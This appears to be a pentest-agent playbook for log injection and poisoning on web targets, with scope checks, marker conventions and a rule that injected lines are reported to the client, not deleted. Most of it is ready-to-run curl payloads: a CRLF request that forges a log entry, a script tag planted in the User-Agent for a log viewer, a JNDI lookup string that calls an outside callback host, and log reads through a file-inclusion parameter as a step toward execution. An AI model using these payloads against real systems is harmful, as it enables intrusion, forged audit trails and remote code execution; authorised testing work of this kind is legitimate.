---
name: vuln-log-injection
description: "Inject into logs and prove the impact: marker in an attacker-controlled field, CRLF log forging, stored XSS in a log viewer, and JNDI-style lookup injection, then chain the log into an inclusion primitive. Poisoned lines are left in place and reported for the client to purge. Triggers: 'log injection', 'log poisoning', 'log forging', 'crlf injection', 'log viewer xss', 'jndi', 'log4shell class', 'user-agent injection', 'log poisoning to rce', 'vuln-log-injection'."
attack: [T1190, T1059]
cwe: [CWE-117]
wstg: [WSTG-INPV-02]
last_reviewed: 2026-12-15
risk: high
intensity: [stealth, balanced, aggressive]
---

# Log Injection and Poisoning

Covers writing attacker-controlled content into logs and proving what that content can do:
execution-through-inclusion, forged entries, rendered script in a log viewer, and lookup injection
resolved by the logging stack.

It does **not** cover clearing or altering existing logs (`c2-evasion/siem-evasion` owns defence
evasion) and does **not** delete what it writes — see the evidence contract below.

## Preconditions

- Engagement initialized via `engagement-start`; target in `scope.txt`
- `kratos-tools` running through the healthy gateway — every command via `kx`
- A reflection point: a log viewer, admin console, alerting UI, or an inclusion primitive
  (`vuln-lfi`) that can read the log path
- For the lookup-injection phase: a callback host declared as `service:<fqdn>` in the engagement
  scope, so the tunnel can reach it without it becoming a target
- `engagement-conventions` read — marker is `pwned-<engagement_id>`

## Phases

### Phase 1 — Locate what logs and what reads the log

Injection without a reflection point is noise in someone's SIEM. Establish both halves first.

```bash
# which fields echo back in errors, headers, or admin views?
docker exec kratos-tools bash -lc 'curl -s -i -b "SESSION=COOKIE" -H "User-Agent: pwned-ENGID-probe" "https://TARGET/" | head -20 | tee /workspace/logs/vuln-log-injection/reflect.txt'

# likely log paths, if an inclusion primitive (vuln-lfi) is already proven
# /var/log/apache2/access.log  /var/log/nginx/access.log  /var/log/auth.log  /var/log/app/app.log
```

Record the server stack from `Server` and error pages: Apache and nginx write different paths and
different formats, and the format decides whether your injected text lands in a quoted field.

### Phase 2 — Inject the marker through every logged field

Use one marker with a timestamp so a line can be identified later, and vary the field rather than the
payload until one is confirmed stored.

```bash
docker exec kratos-tools bash -lc 'for h in "User-Agent" "Referer" "X-Forwarded-For" "X-Real-IP" "Forwarded"; do code=$(curl -s -o /dev/null -w "%{http_code}" -H "$h: pwned-ENGID-UA" "https://TARGET/"); echo "$h $code"; done | tee /workspace/logs/vuln-log-injection/fields.txt'
```

Then confirm storage at the reflection point — not by assumption:

```bash
# example: read the access log through a proven inclusion primitive
docker exec kratos-tools bash -lc 'curl -s -b "SESSION=COOKIE" --get --data-urlencode "file=/var/log/apache2/access.log" "https://TARGET/download" | grep -n "pwned-ENGID-UA" | head -3 | tee /workspace/logs/vuln-log-injection/stored.txt'
```

### Phase 3 — CRLF forging

A newline inside a logged field forges a second entry. Send the newline encoded in the value and let
the server decode before logging.

```bash
docker exec kratos-tools bash -lc 'curl -s -o /dev/null "https://TARGET/search?q=pwned-ENGID%0d%0a10.0.0.1%20-%20-%20%5B01%2FJan%2F2026%5D%20%22GET%20%2Fadmin%20HTTP%2F1.1%22%20200%20pwned-ENGID-FORGED" | tee /workspace/logs/vuln-log-injection/crlf-sent.txt'
```

Verify at the reflection point that the forged line appears as a **separate** entry. If the logger
escapes or strips control characters, the technique does not apply here — record that as the result
rather than escalating the payload.

### Phase 4 — Stored XSS in the viewer

Where an admin console renders raw log text, the injected value executes in the operator's browser.
This is a real finding even though the victim is staff.

```bash
docker exec kratos-tools bash -lc 'curl -s -o /dev/null -H "User-Agent: <script>document.write(\"pwned-ENGID\")</script>" "https://TARGET/"'
```

Prove it by the marker rendering in the viewer, or by a callback from the viewer's browser context.
Do not escalate to session theft in this playbook — that is `vuln-xss` continuation territory.

### Phase 5 — Lookup injection (Log4Shell class)

If the logging stack performs lookups on logged strings, a JNDI-style value triggers an outbound
resolution. That resolution is the proof.

```bash
# the ${...} token must reach the server literally, so build it from a variable:
# a plain "${jndi:...}" would be parsed as (invalid) shell expansion
docker exec kratos-tools bash -lc 'd="\$"; curl -s -o /dev/null -H "User-Agent: ${d}{jndi:ldap://CALLBACK/pwned-ENGID}" "https://TARGET/" | tee /workspace/logs/vuln-log-injection/jndi-sent.txt'
```

Watch the callback host for the hit. A DNS-only hit is a lower-confidence finding than a full
resolution; record which one you observed. If no callback arrives, say so — a silent payload is not
evidence of a vulnerable stack.

### Phase 6 — Chain to inclusion

Hand the exact log path and the line offsets to `vuln-lfi`, which owns the inclusion phase. The join
is one request; the value is that a file the attacker can write becomes a file the server executes.

```bash
docker exec kratos-tools bash -lc 'curl -s -b "SESSION=COOKIE" --get --data-urlencode "file=/var/log/apache2/access.log" "https://TARGET/download" | grep -o "pwned-ENGID" | head -1'
```

### Phase 7 — Report what was written, do not clean it

This playbook leaves its entries in place. Deleting them would destroy the client's audit trail and
hide the test from their own investigation — and per the conventions, log clearing is not in scope.

Record every injected line for the client:

```
# log-lines.txt — one block per injected entry
file: /var/log/apache2/access.log
timestamp: 2026-11-23T04:12:07Z
field: User-Agent
line: 10.0.0.5 - - [23/Nov/2026:04:12:07 +0000] "GET / HTTP/1.1" 200 "-" "pwned-ENGID-UA"
```

The report must carry a **client action required: purge these entries** section listing the same
blocks, so the client can remove them deliberately after review.

## Expected output

- Which field is logged, and at which reflection point it reappears
- Whether control characters survive (forging works) or are neutralised
- Whether the viewer renders raw HTML, with the marker as proof
- Whether lookups are resolved, and whether the callback was DNS-only or a full resolution
- The complete `log-lines.txt` inventory of injected entries

## Evidence

Save under `.pentest/engagement/<target>/evidence/vuln-log-injection-<vector>/`:

- `request.txt` / `response.txt` — the injected request and the reflection that proves storage
- `fields.txt`, `stored.txt`, `crlf-sent.txt`, `jndi-sent.txt` — raw output, unedited
- `log-lines.txt` — mandatory, four fields per entry, as specified in Phase 7
- `README.md` — vectors tried, which one worked, and what the evidence does not show

Append to `findings.md` with class `vuln-log-injection`. Include the log path in the finding, because
the client needs it to act.

## PoC

**The injected line is the proof.**

- Stored: the marker appears at the reflection point, quoted from `log-lines.txt`
- Forged: the injected newline produced a second, attacker-authored entry
- Viewer XSS: the marker executes in the console, callback captured if OOB is configured
- Lookup: the callback host records the resolution, with the class of hit stated

No entry is removed. The evidence package and the report both enumerate what remains.

## Continuation

| Capability reached | Route | Condition |
|---|---|---|
| Include the poisoned log to execute | `vuln-lfi` then `vuln-rce` | target in scope; blast radius and rollback recorded |
| Viewer XSS to session impact | `vuln-xss` | in scope; the operator's own test account is the victim |
| Lookup injection to code execution | `vuln-rce` | in scope; exploitation on a lab replica unless the client accepts the risk |
| Removal of injected entries | **client action** | never by the agent — report the inventory instead |
| Evading or disabling the logging stack | `c2-evasion/siem-evasion` | separate playbook; client log destruction stays out of scope |

## Next phase

- → `vuln-lfi` when the log is reachable through a file parameter
- → `vuln-xss` when the viewer renders attacker HTML
- → `report-generation` when the inventory is complete

## Definition of done

- [ ] Marker injected in an attacker-controlled field; CRLF/viewer/JNDI probes and log-poison chain conditions recorded.
- [ ] Scope-cited evidence under `evidence/` and an entry in `findings.md` (or a recorded negative probe); coverage state updated.

## Limitations

- Injected lines remain for client purge and are reported; log storage/rotation varies; JNDI/gadget execution routes to vuln-deserialization.

## References

- OWASP WSTG — Testing for Reflected XSS (log-viewer rendering): https://owasp.org/www-project-web-security-testing-guide/
- PortSwigger — HTTP response splitting / CRLF injection: https://portswigger.net/web-security
- Apache — Log files and formats: https://httpd.apache.org/docs/current/logs.html
- nginx — `ngx_http_log_module`: https://nginx.org/en/docs/http/ngx_http_log_module.html
